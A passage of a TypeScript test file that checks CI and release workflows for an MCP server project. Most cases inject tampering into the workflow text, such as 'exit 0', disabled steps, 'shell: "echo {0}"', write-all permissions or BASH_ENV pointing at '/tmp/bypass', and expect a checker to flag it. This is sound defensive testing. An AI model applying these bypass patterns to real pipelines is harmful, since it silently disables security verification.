      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceAllExactly(mcpbInputs.release, '.type == "commit" and .sha == $sha', '.type == "commit"', 3)
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceAllExactly(mcpbInputs.release, '.type == "tag" and .sha == $sha', '.type == "tag"', 3)
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    for (const [label, weakenedRelease] of [
      [
        "alternate definition",
        replaceExactly(
          mcpbInputs.release,
          "          assert_stable_github_advance() {",
          "          function assert_remote_tag_identity { return 0; }\n" + "          assert_stable_github_advance() {"
        )
      ],
      [
        "definition suffix",
        replaceExactly(
          mcpbInputs.release,
          "          }\n          assert_stable_github_advance() {",
          "          }; exit 0\n          assert_stable_github_advance() {"
        )
      ],
      [
        "comment-disabled call",
        replaceExactly(
          mcpbInputs.release,
          "          assert_remote_tag_identity\n          # A retry may reuse",
          "          true # assert_remote_tag_identity\n          # A retry may reuse"
        )
      ]
    ] as const) {
      expect(
        mcpbContractProblems({ ...mcpbInputs, release: weakenedRelease }),
        `remote tag identity ${label} must invalidate release provenance`
      ).toContain(
        "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
      );
    }
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceExactly(
          mcpbInputs.release,
          `"repos/\${{ github.repository }}/releases?per_page=100"`,
          `"repos/\${{ github.repository }}/releases/tags/$TAG"`,
          6
        )
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );

    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceExactly(mcpbInputs.release, "Final release contains unexpected asset", "Final asset accepted")
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        packageJson: replaceExactly(mcpbInputs.packageJson, '"tmp": "0.2.7"', '"tmp": "0.0.33"')
      })
    ).toContain("MCPB dev graph must override tmp to patched 0.2.7 without the orphaned legacy helper");
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        docsApi: replaceExactly(mcpbInputs.docsApi, "| `--no-prompts`", "| `--prompts-hidden`")
      })
    ).toContain("Basic isolation flags must be shared by stdio/HTTP, documented, and preserve full defaults");
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        consumer: replaceExactly(mcpbInputs.consumer, '["2.1.11"]', '["1.19.9"]')
      })
    ).toContain(
      "MCPB consumer must prove exact inventory, transparency records, resources, omitted deps, negatives, and post-refusal liveness"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        server: replaceExactly(mcpbInputs.server, "const embeddingIndexEnabled = opts.embeddingIndex !== false", "true")
      })
    ).toContain("Basic isolation flags must be shared by stdio/HTTP, documented, and preserve full defaults");
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        build: replaceExactly(
          mcpbInputs.build,
          'path.join(STAGE, "sbom.cdx.json")',
          'path.join(STAGE, "sbom-disabled.json")',
          2
        )
      })
    ).toContain(
      "MCPB builder must pin upstream, omit unsafe feature deps, two-pass inventory official bytes, ship transparency records, and guard owned cleanup"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        build: replaceExactly(
          mcpbInputs.build,
          'path.join(STAGE, "third-party-licenses.json")',
          'path.join(STAGE, "third-party-disabled.json")',
          2
        )
      })
    ).toContain(
      "MCPB builder must pin upstream, omit unsafe feature deps, two-pass inventory official bytes, ship transparency records, and guard owned cleanup"
    );

    // NEGATIVE controls: the invariant rejects both the old floating-22 leg
    // and a floor that no longer matches package.json.
    expect(
      nodeFloorCiProblems(replaceExactly(ci, 'node-version: "22.13.0"', "node-version: 22", 8), pkg.engines?.node)
    ).toContain("test (22) must run exact engines.node floor 22.13.0");
    expect(nodeFloorCiProblems(ci, ">=22.14.0")).toContain("test (22) must run exact engines.node floor 22.14.0");
    expect(nodeFloorCiProblems(ci, "22.13.0")).toEqual(["engines.node must be one exact >=X.Y.Z floor"]);
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, '      NPM_CONFIG_ENGINE_STRICT: "true"', '      NPM_CONFIG_ENGINE_STRICT: "false"', 8),
        pkg.engines?.node
      )
    ).toContain("test job must enforce npm engine-strict");
    expect(
      nodeFloorCiProblems(replaceExactly(ci, "if (declared !== expected)", "if (false)"), pkg.engines?.node)
    ).toContain("test floor runtime assertion is missing");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "- name: Probe native SQLite and FTS5 at declared floor\n        if: matrix.floor",
          "- name: Probe native SQLite and FTS5 at declared floor\n        if: false"
        ),
        pkg.engines?.node
      )
    ).toContain("test floor native SQLite/FTS probe is missing");
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "      - run: npm test\n        env:", "      - run: echo npm test\n        env:"),
        pkg.engines?.node
      )
    ).toContain("test floor job missing npm test");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '    timeout-minutes: 20\n    env:\n      NPM_CONFIG_ENGINE_STRICT: "true"\n    strategy:',
          '    timeout-minutes: 20\n    continue-on-error: true\n    env:\n      NPM_CONFIG_ENGINE_STRICT: "true"\n    strategy:'
        ),
        pkg.engines?.node
      )
    ).toContain("test job must not declare continue-on-error");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '          node-version: "22.13.0"\n' +
            "          cache: npm\n" +
            "      - name: Install deps (npm ci with retry)",
          "          node-version: 22\n" + "          cache: npm\n" + "      - name: Install deps (npm ci with retry)"
        ),
        pkg.engines?.node
      )
    ).toContain("smoke must run exact engines.node floor 22.13.0");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "    runs-on: windows-2025\n    timeout-minutes: 20\n    defaults:",
          "    runs-on: ubuntu-latest\n    timeout-minutes: 20\n    defaults:"
        ),
        pkg.engines?.node
      )
    ).toContain("test-windows must preserve its exact name and pinned windows-2025 runner");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '          node-version: "22.13.0"\n' +
            "          cache: npm\n" +
            "          cache-dependency-path: package-lock.json\n" +
            "      - name: Assert real case-insensitive Windows filesystem",
          "          node-version: 22\n" +
            "          cache: npm\n" +
            "          cache-dependency-path: package-lock.json\n" +
            "      - name: Assert real case-insensitive Windows filesystem"
        ),
        pkg.engines?.node
      )
    ).toContain("test-windows must run exact engines.node floor 22.13.0");
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "      NPM_CONFIG_SCRIPT_SHELL: 'C:\\Program Files\\Git\\bin\\bash.exe'\n", ""),
        pkg.engines?.node
      )
    ).toContain("test-windows must run npm lifecycle scripts through pinned Git Bash");
    expect(nodeFloorCiProblems(replaceExactly(ci, '"caseprobe.md"', '"CaseProbe.md"'), pkg.engines?.node)).toContain(
      "test-windows platform and case-insensitive filesystem assertion is missing"
    );
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "      - name: Probe native SQLite and FTS5 on Windows\n",
          "      - name: Probe native SQLite and FTS5 on Windows\n        if: false\n"
        ),
        pkg.engines?.node
      )
    ).toContain("test-windows steps must be unconditional and must not declare continue-on-error");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '              throw new Error("Windows filesystem probe is not case-insensitive");',
          "              return;"
        ),
        pkg.engines?.node
      )
    ).toContain("test-windows platform and case-insensitive filesystem assertion is missing");
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, 'if (row?.body !== "windows probe")', 'if (row?.body === "windows probe")'),
        pkg.engines?.node
      )
    ).toContain("test-windows native SQLite/FTS probe is missing");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "      - run: npm test -- tests/windows-path-safety.test.ts",
          "      - run: echo npm test -- tests/windows-path-safety.test.ts"
        ),
        pkg.engines?.node
      )
    ).toContain("test-windows missing the executable hostile-filesystem suite");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "        run: npm test -- tests/watcher-activation-guard.test.ts",
          "        run: echo npm test -- tests/watcher-activation-guard.test.ts"
        ),
        pkg.engines?.node
      )
    ).toContain("test-windows missing the exact watcher activation-guard suite");
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "        run: npm run render:preview", "        run: echo npm run render:preview"),
        pkg.engines?.node
      )
    ).toContain("docs job must regenerate and fail closed on social-preview byte drift");
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "  docs:\n    runs-on: ubuntu-latest", "  docs:\n    if: false\n    runs-on: ubuntu-latest"),
        pkg.engines?.node
      )
    ).toContain("docs job must regenerate and fail closed on social-preview byte drift");
    const ciWithoutPreviewRender = replaceExactly(
      ci,
      "      - id: preview_render\n        run: npm run render:preview\n",
      ""
    );
    const ciWithLatePreviewRender = replaceExactly(
      ciWithoutPreviewRender,
      "        run: git diff --exit-code -- assets/social-preview.png\n",
      "        run: git diff --exit-code -- assets/social-preview.png\n" +
        "      - id: preview_render\n" +
        "        run: npm run render:preview\n"
    );
    expect(nodeFloorCiProblems(ciWithLatePreviewRender, pkg.engines?.node)).toContain(
      "docs job must regenerate and fail closed on social-preview byte drift"
    );
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "      - name: Require committed social-preview bytes\n",
          "      - name: Require committed social-preview bytes\n        if: false\n"
        ),
        pkg.engines?.node
      )
    ).toContain("docs job must regenerate and fail closed on social-preview byte drift");
    const previewExportBlock =
      "      - name: Export remotely rendered social preview\n" +
      "        id: preview_artifact\n" +
      "        uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7\n" +
      "        with:\n" +
      "          name: rendered-social-preview\n" +
      "          path: assets/social-preview.png\n" +
      "          if-no-files-found: error\n" +
      "          retention-days: 3\n" +
      "          compression-level: 0\n";
    expect(nodeFloorCiProblems(replaceExactly(ci, previewExportBlock, ""), pkg.engines?.node)).toContain(
      "docs job must export the remotely rendered social preview before byte-drift enforcement"
    );
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "          path: assets/social-preview.png", "          path: assets/stale-preview.png"),
        pkg.engines?.node
      )
    ).toContain("docs job must export the remotely rendered social preview before byte-drift enforcement");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "          name: rendered-social-preview\n" +
            "          path: assets/social-preview.png\n" +
            "          if-no-files-found: error",
          "          name: rendered-social-preview\n" +
            "          path: assets/social-preview.png\n" +
            "          if-no-files-found: warn"
        ),
        pkg.engines?.node
      )
    ).toContain("docs job must export the remotely rendered social preview before byte-drift enforcement");
    const ciWithoutPreviewExport = replaceExactly(ci, previewExportBlock, "");
    const ciWithLatePreviewExport = replaceExactly(
      ciWithoutPreviewExport,
      "        run: git diff --exit-code -- assets/social-preview.png\n",
      `        run: git diff --exit-code -- assets/social-preview.png\n${previewExportBlock}`
    );
    expect(nodeFloorCiProblems(ciWithLatePreviewExport, pkg.engines?.node)).toContain(
      "docs job must export the remotely rendered social preview before byte-drift enforcement"
    );
    expect(
      nodeFloorCiProblems(replaceExactly(ci, "    needs: [test, test-windows]", "    needs: [test]"), pkg.engines?.node)
    ).toContain("smoke must wait for exactly the Linux matrix and blocking Windows job");
    expect(
      nodeFloorCiProblems(replaceExactly(ci, `    if: \${{ always() }}`, "    if: success()", 4), pkg.engines?.node)
    ).toContain("smoke must run its prerequisite gate even after an upstream failure");
    expect(nodeFloorCiProblems(replaceExactly(ci, ' ] || [ "', ' ] && [ "'), pkg.engines?.node)).toContain(
      "smoke prerequisite gate must fail closed on either Linux or Windows failure"
    );
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "      - name: Require Linux and Windows test prerequisites\n",
          "      - name: Require Linux and Windows test prerequisites\n        if: false\n"
        ),
        pkg.engines?.node
      )
    ).toContain("smoke prerequisite gate must fail closed on either Linux or Windows failure");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "      - name: JSON-RPC smoke test (scan path)\n",
          "      - name: JSON-RPC smoke test (scan path)\n        if: false\n"
        ),
        pkg.engines?.node
      )
    ).toContain("smoke functional steps must be unconditional and fail-capable");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "            exit 1\n          fi\n      - uses: actions/checkout@",
          "            exit 0\n          fi\n      - uses: actions/checkout@"
        ),
        pkg.engines?.node
      )
    ).toContain("smoke prerequisite gate must fail closed on either Linux or Windows failure");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "          - label: windows\n            os: windows-2025",
          "          - label: windows\n            os: ubuntu-latest",
          3
        ),
        pkg.engines?.node
      )
    ).toContain("protocol-conformance matrix must preserve its exact blocking platform inventory");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "          - label: macos\n            os: macos-latest",
          "          - label: macos\n            os: ubuntu-latest",
          2
        ),
        pkg.engines?.node
      )
    ).toContain("package-consumer matrix must preserve its exact blocking platform inventory");
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "    needs: protocol-conformance-matrix", "    needs: test"),
        pkg.engines?.node
      )
    ).toContain("protocol-conformance aggregate must fail closed over every matrix lane");
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "npm run schema:inventory -- --write", "echo schema inventory disabled"),
        pkg.engines?.node
      )
    ).toContain("docs job must export and fail closed on remotely captured MCP schema drift");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "          node scripts/package-consumer.mjs \\\n",
          "          node scripts/package-consumer-disabled.mjs \\\n"
        ),
        pkg.engines?.node
      )
    ).toContain("package-consumer matrix must be exact-floor, unconditional, fail-capable, built, and executable");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "      - name: Verify canonical MCPB content and official-client contract\n        run: npm run mcpb:verify",
          "      - name: Verify canonical MCPB content and official-client contract\n        run: echo mcpb-verification-disabled"
        ),
        pkg.engines?.node
      )
    ).toContain(
      "mcpb-basic matrix must be exact-floor, unconditional, fail-capable, and consume the canonical artifact"
    );
    expect(
      nodeFloorCiProblems(replaceExactly(ci, "    needs: mcpb-basic-matrix", "    needs: test"), pkg.engines?.node)
    ).toContain("mcpb-basic aggregate must fail closed over every matrix lane");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "      - name: Export inspectable canonical MCPB candidate and transparency records\n" +
            "        id: mcpb_export\n" +
            "        uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7",
          "      - name: Export inspectable canonical MCPB candidate and transparency records\n" +
            "        id: mcpb_export\n" +
            "        uses: actions/upload-artifact@v7"
        ),
        pkg.engines?.node
      )
    ).toContain(
      "mcpb-basic package job must build, verify, and export one fail-closed canonical Linux bundle with inventory, SBOM, and notices"
    );
    const artifactCanaryProblem =
      "mcpb-basic package job must grant scoped Actions read access and verify the uploaded artifact by exact ID and digest";
    expect(
      nodeFloorCiProblems(replaceExactly(ci, "    timeout-minutes: 40", "    timeout-minutes: 30"), pkg.engines?.node)
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "      actions: read\n      contents: read", "      contents: read"),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "  lint:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5",
          "  lint:\n    runs-on: ubuntu-latest\n    timeout-minutes: 5\n" +
            "    permissions:\n      actions: read\n      contents: read"
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "permissions:\n  contents: read", "permissions:\n  actions: read\n  contents: read"),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "permissions:\n  contents: read", "permissions: read-all"),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "permissions:\n  contents: read", "permissions: write-all"),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(replaceExactly(ci, "permissions:\n  contents: read\n", ""), pkg.engines?.node)
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "permissions:\n  contents: read\n",
          'permissions:\n  contents: read\n\nenv:\n  BASH_ENV: "/tmp/bypass"\n'
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '    env:\n      NPM_CONFIG_ENGINE_STRICT: "true"\n      NPM_CONFIG_SCRIPT_SHELL: /bin/bash\n    steps:\n',
          '    env:\n      NPM_CONFIG_ENGINE_STRICT: "true"\n      NPM_CONFIG_SCRIPT_SHELL: /bin/bash\n' +
            '      BASH_ENV: "/tmp/bypass"\n    steps:\n'
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "        id: mcpb_export\n" +
            "        uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7",
          "        uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7"
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          `          ARTIFACT_ID: \${{ steps.mcpb_export.outputs.artifact-id }}`,
          `          ARTIFACT_ID: \${{ steps.mcpb_export.outputs.artifact-url }}`
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, `          ARTIFACT_ID: \${{ steps.mcpb_export.outputs.artifact-id }}\n`, ""),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '"repos/$GITHUB_REPOSITORY/actions/artifacts/$ARTIFACT_ID/zip"',
          '"repos/$GITHUB_REPOSITORY/actions/artifacts/$GITHUB_RUN_ID/zip"'
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          `          ARTIFACT_DIGEST: \${{ steps.mcpb_export.outputs.artifact-digest }}`,
          `          ARTIFACT_DIGEST: \${{ steps.mcpb_export.outputs.artifact-id }}`
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, `          ARTIFACT_DIGEST: \${{ steps.mcpb_export.outputs.artifact-digest }}\n`, ""),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '          BASH_ENV: ""\n          GH_HOST: github.com\n',
          '          BASH_ENV: "/tmp/bypass"\n          GH_HOST: github.com\n'
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          `          ARTIFACT_DIGEST: \${{ steps.mcpb_export.outputs.artifact-digest }}\n        shell: bash`,
          `          ARTIFACT_DIGEST: \${{ steps.mcpb_export.outputs.artifact-digest }}\n        shell: "echo {0}"`
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "      contents: read\n    outputs:\n      artifact_name:",
          '      contents: read\n    defaults:\n      run:\n        shell: "echo {0}"\n    outputs:\n      artifact_name:'
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(replaceExactly(ci, "^[0-9a-f]{64}$", "^(sha256:)?[0-9a-f]{64}$"), pkg.engines?.node)
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "Accept: application/vnd.github+json", "Accept: application/octet-stream"),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, '              -H "Accept: application/vnd.github+json" \\\n', ""),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(replaceExactly(ci, "timeout --kill-after=5s 30s gh api", "gh api"), pkg.engines?.node)
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "timeout --kill-after=5s 30s gh api", "timeout 30s gh api"),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(ci, "for attempt in {1..12}; do", "for attempt in {1..13}; do"),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '          set -euo pipefail\n          if [[ ! "$ARTIFACT_ID" =~',
          '          set -euo pipefail\n          exit 0\n          if [[ ! "$ARTIFACT_ID" =~'
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "          downloaded=false\n          for attempt in {1..12}; do",
          "          downloaded=false\n          downloaded=true\n          for attempt in {1..12}; do"
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "              ACTUAL_DIGEST=$(sha256sum \"$CANDIDATE_ZIP\" | awk '{print $1}')\n",
          "              ACTUAL_DIGEST=$(sha256sum \"$CANDIDATE_ZIP\" | awk '{print $1}')\n" +
            '              ARTIFACT_DIGEST="$ACTUAL_DIGEST"\n'
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '              if [ "$ACTUAL_DIGEST" != "$ARTIFACT_DIGEST" ]; then\n' +
            '                echo "::error::downloaded Actions artifact digest differs from upload output"\n' +
            "                exit 1\n" +
            "              fi",
          '              if [ "$ACTUAL_DIGEST" = "$ARTIFACT_DIGEST" ]; then\n' +
            '                echo "::error::downloaded Actions artifact digest differs from upload output"\n' +
            "                exit 1\n" +
            "              fi"
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '          if [ "$downloaded" != "true" ]; then\n' +
            '            echo "::error::Actions artifact $ARTIFACT_ID was not downloadable after 12 bounded attempts"\n' +
            "            exit 1\n" +
            "          fi",
          '          if [ "$downloaded" != "true" ]; then\n' +
            '            echo "::error::Actions artifact $ARTIFACT_ID was not downloadable after 12 bounded attempts"\n' +
            "            true\n" +
            "          fi"
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '          echo "Verified Actions artifact id=$ARTIFACT_ID sha256=$ARTIFACT_DIGEST"',
          '          echo "Verified Actions artifact id=$ARTIFACT_ID"'
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "          compression-level: 0\n" + "      - name: Verify uploaded MCPB artifact through Actions REST",
          "          compression-level: 0\n" +
            "      - run: true\n" +
            "      - name: Verify uploaded MCPB artifact through Actions REST"
        ),
        pkg.engines?.node
      )
    ).toContain(artifactCanaryProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "      - name: Download canonical Linux MCPB candidate\n" +
            "        uses: actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c # v8.0.1",
          "      - name: Download canonical Linux MCPB candidate\n" + "        uses: actions/download-artifact@v8"
        ),
        pkg.engines?.node
      )
    ).toContain("mcpb-basic matrix must consume the exact pinned canonical Linux artifact on every OS");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "          path: artifacts\n          digest-mismatch: error",
          "          path: artifacts\n          digest-mismatch: warn"
        ),
        pkg.engines?.node
      )
    ).toContain("mcpb-basic matrix must consume the exact pinned canonical Linux artifact on every OS");
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "          path: artifacts\n          digest-mismatch: error",
          "          path: .\n          digest-mismatch: error"
        ),
        pkg.engines?.node
      )
    ).toContain("mcpb-basic matrix must consume the exact pinned canonical Linux artifact on every OS");
    const dockerTimeoutProblem = "docker smoke probes must be exactly bounded and fail closed on process status";
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "  docker:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10",
          "  docker:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    continue-on-error: true"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "  docker:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10",
          "  docker:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    needs: test-macos"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "      - name: CLI smoke — the bin runs inside the image\n",
          "      - name: CLI smoke — the bin runs inside the image\n        if: false\n"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "      - name: MCP tools/list smoke — stdio introspection (what Glama does)\n",
          "      - name: MCP tools/list smoke — stdio introspection (what Glama does)\n        continue-on-error: true\n"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "      - name: CLI smoke — the bin runs inside the image\n" +
            "        # here-string `grep <<<` avoids the `grep -q` early-close EPIPE that, under",
          "      - name: CLI smoke — the bin runs inside the image\n" +
            "        continue-on-error: true\n" +
            "        # here-string `grep <<<` avoids the `grep -q` early-close EPIPE that, under"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '        env:\n          BASH_ENV: ""\n        shell: bash\n        run: |\n' +
            "          docker_status=0\n" +
            "          out=$(timeout --kill-after=10s 60s docker run --rm enquire-mcp:ci --help)",
          '        env:\n          BASH_ENV: ""\n        shell: "echo {0}"\n        run: |\n' +
            "          docker_status=0\n" +
            "          out=$(timeout --kill-after=10s 60s docker run --rm enquire-mcp:ci --help)"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "timeout --kill-after=10s 60s docker run --rm enquire-mcp:ci --help",
          "timeout 60s docker run --rm enquire-mcp:ci --help"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "      - name: Build the introspection image\n        run: docker build -t enquire-mcp:ci .",
          "      - name: CLI smoke — the bin runs inside the image\n        run: true\n" +
            "      - name: Build the introspection image\n        run: docker build -t enquire-mcp:ci ."
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '          echo "OK — tools/list returned obsidian_search over stdio"',
          '          echo "OK — tools/list returned obsidian_search over stdio"\n' +
            "      - name: Unbounded extra Docker probe\n" +
            "        run: docker run --rm enquire-mcp:ci --help"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "timeout --kill-after=10s 90s docker run --rm -i enquire-mcp:ci",
          "timeout 90s docker run --rm -i enquire-mcp:ci"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "out=$(timeout --kill-after=10s 60s docker run --rm enquire-mcp:ci --help) || docker_status=$?",
          "out=$(timeout --kill-after=10s 60s docker run --rm enquire-mcp:ci --help) || true"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "| timeout --kill-after=10s 90s docker run --rm -i enquire-mcp:ci) || docker_status=$?",
          "| timeout --kill-after=10s 90s docker run --rm -i enquire-mcp:ci) || true"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          '          if [ "$docker_status" -ne 0 ]; then\n' +
            '            echo "::error::Docker CLI smoke exited with status $docker_status"\n' +
            "            printf '%s\\n' \"$out\" | tail -c 600\n" +
            "            exit 1\n" +
            "          fi",
          '          if [ "$docker_status" -ne 0 ]; then\n' +
            '            echo "::error::Docker CLI smoke exited with status $docker_status"\n' +
            "            printf '%s\\n' \"$out\" | tail -c 600\n" +
            "            true\n" +
            "          fi"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
          "          docker_status=0\n" +
            "          out=$(timeout --kill-after=10s 60s docker run --rm enquire-mcp:ci --help)",
          "          docker_status=0\n" +
            "          docker run --rm enquire-mcp:ci --help >/dev/null\n" +
            "          out=$(timeout --kill-after=10s 60s docker run --rm enquire-mcp:ci --help)"
        ),
        pkg.engines?.node
      )
    ).toContain(dockerTimeoutProblem);
    expect(
      nodeFloorCiProblems(
        replaceExactly(
          ci,
